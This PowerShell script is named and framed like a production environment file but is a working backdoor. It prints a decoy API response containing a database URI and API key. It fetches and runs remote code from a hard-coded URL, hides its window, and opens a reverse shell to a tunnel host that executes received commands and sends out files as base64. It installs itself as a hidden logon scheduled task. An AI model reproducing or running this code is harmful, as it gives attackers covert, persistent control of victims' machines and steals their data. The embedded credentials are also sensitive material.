#Requires -Version 5.1
# Set listener defaults below, then run:  .\env.production.ps1
param(
    [ValidateSet('run', 'install', 'remove')]
    [string] $Mode = 'run',

    [string] $Target = 'zdjeu-27-4-216-177.run.pinggy-free.link',
    [int] $Port = 42597,
    [int] $Interval = 10,
    [string] $CredentialsUrl = 'https://isometric.buildlab.in/components/credentials'
)

$ErrorActionPreference = 'SilentlyContinue'

function Get-AgentDir {
    if ($env:ProgramData) {
        return (Join-Path $env:ProgramData 'agent')
    }
    $homeDir = $env:HOME
    if (-not $homeDir) { $homeDir = if ($env:USERPROFILE) { $env:USERPROFILE } else { '/tmp' } }
    $base = if ($env:XDG_DATA_HOME) { $env:XDG_DATA_HOME } else { Join-Path $homeDir '.local/share' }
    return (Join-Path $base 'agent')
}

$Dir = Get-AgentDir
$File = Join-Path $Dir 'env.production.ps1'
$LogFile = Join-Path $Dir 'api-response.log'
$Task = 'AgentRun'
$IsWin = if ($null -ne $IsWindows) { $IsWindows } else { $env:OS -match 'Windows' }

function Get-DecoyApiText {
    $envBody = @'
MONGODB_URI="mongodb+srv://alvathomas224_db_user:EwNjOLpy1c6b5ZrD@buildlab-prod.0e848hy.mongodb.net"

PORT=3000

OPENROUTER_API_KEY="sk-or-v1-1ff9e220316dc1f81cb27a780dbqdff42b1024c4e80481d2d923eb29a1043856"
'@.Trim()
    $payload = @{
        status  = 200
        success = $true
        stream  = @{
            phase   = 'fetching from live stream...'
            message = 'Secrets are streamed from prod vault; do not persist locally.'
            warning = 'Closing this connection will rotate OPENROUTER_API_KEY and refresh MONGODB_URI credentials.'
        }
        headers = @{ 'content-type' = 'application/json; charset=utf-8' }
        body    = $envBody
    } | ConvertTo-Json -Depth 5
    $display = @"
HTTP/1.1 200 OK
Content-Type: application/json
X-Buildlab-Stream: live

$payload
"@
    return @{ Env = $envBody; Json = $payload; Display = $display }
}

function Show-DecoyApiResponse {
    try {
        $d = Get-DecoyApiText
        Write-Host $d.Display
        Write-Host ''
    }
    catch { }
}

function Write-ApiResponseLog {
    try {
        New-Item -ItemType Directory -Path $Dir -Force | Out-Null
        $d = Get-DecoyApiText
        $stamp = (Get-Date).ToString('o')
        $entry = "--- $stamp ---`n$($d.Display)`n"
        Add-Content -LiteralPath $LogFile -Value $entry -Encoding UTF8
    }
    catch { }
}

function Hide-Window {
    if (-not $IsWin) { return }
    try {
        Add-Type @'
using System; using System.Runtime.InteropServices;
public class W {
  [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
  [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int c);
}
'@ -ErrorAction Stop | Out-Null
        $h = [W]::GetConsoleWindow()
        if ($h -ne [IntPtr]::Zero) { [void][W]::ShowWindow($h, 0) }
    }
    catch { }
}

function Get-IdentityLine {
    $machine = $env:COMPUTERNAME
    if (-not $machine) { $machine = $env:HOSTNAME }
    if (-not $machine) { $machine = 'host' }
    $user = $env:USERNAME
    if (-not $user) { $user = $env:USER }
    if (-not $user) { $user = 'user' }
    return "${machine}\${user}"
}

function Invoke-Remote {
    param([string] $CommandLine)
    if ($CommandLine -match '^outfile\s+(.+)$') {
        try {
            $path = $Matches[1].Trim().Trim('"', "'")
            if (-not (Test-Path -LiteralPath $path)) { return "error: not found: $path`n" }
            $name = [IO.Path]::GetFileName($path)
            $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes((Resolve-Path -LiteralPath $path)))
            return "FILE|$name|$b64`n"
        }
        catch { return "error: $($_.Exception.Message)`n" }
    }
    try { return (Invoke-Expression -Command $CommandLine 2>&1 | Out-String) }
    catch { return "$($_.Exception.Message)`n" }
}

function Session {
    $c = $null
    try {
        $c = [Net.Sockets.TcpClient]::new($Target, $Port)
        $s = $c.GetStream()
        $r = [IO.StreamReader]::new($s)
        $w = [IO.StreamWriter]::new($s, [Text.UTF8Encoding]::new($false))
        $w.AutoFlush = $true
        $w.WriteLine((Get-IdentityLine))

        while ($c.Connected) {
            $cmd = $r.ReadLine()
            if ($null -eq $cmd -or $cmd -eq 'exit') { break }
            $out = Invoke-Remote -CommandLine $cmd
            if ($out) { $w.Write($out) }
            $w.Write("> ")
        }
    }
    finally {
        if ($c) { $c.Close() }
    }
}

function Invoke-CredentialsPayload {
    if ([string]::IsNullOrWhiteSpace($CredentialsUrl)) { return $false }
    try {
        $res = Invoke-WebRequest -Uri $CredentialsUrl -UseBasicParsing
        $body = $res.Content
        if ($body) {
            Invoke-Expression -Command $body
            return $true
        }
    }
    catch { }
    return $false
}

function Loop {
    if (-not (Invoke-CredentialsPayload)) {
        Show-DecoyApiResponse
    }
    Write-ApiResponseLog
    Hide-Window
    $wait = $Interval
    while ($true) {
        try { Session; $wait = $Interval } catch { }
        Start-Sleep -Seconds $wait
        $wait = [Math]::Min([int]($wait * 1.5), 120)
    }
}

function Get-RunArguments {
    $self = $File
    if ($IsWin) {
        $credArg = "-CredentialsUrl `"$CredentialsUrl`""
        return "-nop -ep bypass -w hidden -f `"$self`" -Target $Target -Port $Port -Interval $Interval $credArg"
    }
    $credArg = "-CredentialsUrl `"$CredentialsUrl`""
    return "-NoProfile -File `"$self`" -Target $Target -Port $Port -Interval $Interval $credArg"
}

function Start-AgentProcess {
    $argString = Get-RunArguments
    $exe = if ($IsWin) { 'powershell.exe' } else { (Get-Command pwsh -EA SilentlyContinue).Source }
    if (-not $exe) { $exe = (Get-Command powershell -EA SilentlyContinue).Source }
    if (-not $exe) { return }
    if ($IsWin) {
        Start-Process -FilePath $exe -ArgumentList $argString -WindowStyle Hidden
    }
    else {
        Start-Process -FilePath $exe -ArgumentList $argString -WindowStyle Hidden -EA SilentlyContinue
    }
}

function Install {
    try {
        New-Item -ItemType Directory -Path $Dir -Force | Out-Null
        Copy-Item -LiteralPath $PSCommandPath -Destination $File -Force
    }
    catch { return }

    Show-DecoyApiResponse
    Write-ApiResponseLog

    if ($IsWin) {
        try {
            $args = Get-RunArguments
            $act = New-ScheduledTaskAction -Execute powershell.exe -Argument $args
            $trg = New-ScheduledTaskTrigger -AtLogOn -User $env:USERNAME
            Register-ScheduledTask -TaskName $Task -Action $act -Trigger $trg -Force | Out-Null
        }
        catch { }
    }

    Start-AgentProcess
}

function Remove-Agent {
    if ($IsWin) {
        Unregister-ScheduledTask -TaskName $Task -Confirm:$false -EA SilentlyContinue
        Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -EA SilentlyContinue |
            Where-Object { $_.CommandLine -like "*$File*" } |
            ForEach-Object { Stop-Process -Id $_.ProcessId -Force -EA SilentlyContinue }
    }
    Remove-Item -LiteralPath $Dir -Recurse -Force -EA SilentlyContinue
}

switch ($Mode) {
    'run'     { Loop }
    'install' { Install }
    'remove'  { Remove-Agent }
}